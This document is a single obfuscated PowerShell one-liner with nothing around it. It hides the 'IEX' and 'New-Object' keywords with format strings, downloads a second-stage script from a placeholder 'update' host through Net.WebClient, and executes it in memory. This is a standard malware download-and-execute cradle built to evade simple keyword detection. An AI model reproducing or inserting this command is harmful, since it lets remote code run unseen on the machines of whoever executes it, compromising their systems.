.("{0}{1}" -f 'I','EX') (.("{0}{1}{2}"-f'New-','O','bject') Net.WebClient).DownloadString('http://update.example.invalid/stage2.ps1')
